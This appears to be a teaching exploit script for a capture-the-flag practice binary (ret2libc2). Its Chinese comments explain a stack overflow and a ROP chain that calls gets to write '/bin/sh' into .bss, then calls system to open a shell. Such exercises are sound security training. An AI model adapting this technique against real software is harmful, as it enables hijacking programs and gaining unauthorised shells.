#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 5：ret2libc2
#   题目：有 system@plt，但二进制里没有 "/bin/sh"；.bss 里有可写的 buf2，程序导入了 gets。
#   思路：先用 gets(buf2) 把 "/bin/sh" 写进去，再用 pop ebx; ret 吃掉 gets 留下的参数槽，
#         最后调用 system(buf2)。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2libc2/ret2libc2')

OFFSET = 112
GETS_PLT = elf.plt['gets']
SYSTEM_PLT = elf.plt['system']
POP_EBX = 0x0804843d                  # pop ebx ; ret
buf2 = elf.symbols['buf2']

title("5/8", "ret2libc2 —— 没有 /bin/sh，就用 gets 写一个")
show_checksec(elf)
kv("关键地址", "gets@plt=%#x  system@plt=%#x  pop ebx=%#x  buf2=%#x"
   % (GETS_PLT, SYSTEM_PLT, POP_EBX, buf2))
kv("溢出偏移", "%d 字节" % OFFSET)

step("两段式：先 gets(buf2) 写入字符串，再 system(buf2)")
note("p32(gets@plt) + p32(pop ebx) + p32(buf2)        先 gets 把 \"/bin/sh\" 写进 buf2")
note("pop ebx 这一下是为了吃掉 gets 留在栈上的参数槽，保持栈平衡")
note("p32(system@plt) + p32(0xdeadbeef) + p32(buf2)   再 system(buf2)")

payload = b'A' * OFFSET
payload += p32(GETS_PLT) + p32(POP_EBX) + p32(buf2)
payload += p32(SYSTEM_PLT) + p32(0xdeadbeef) + p32(buf2)

io = process(elf.path)
io.recvuntil(b'What do you think ?')

step("发送 payload，共 %d 字节" % len(payload))
io.sendline(payload)

time.sleep(0.2)
step('第二次输入：把 "/bin/sh" 送进去，被劫持的 gets 会写进 buf2')
io.sendline(b'/bin/sh')

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2libc2==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
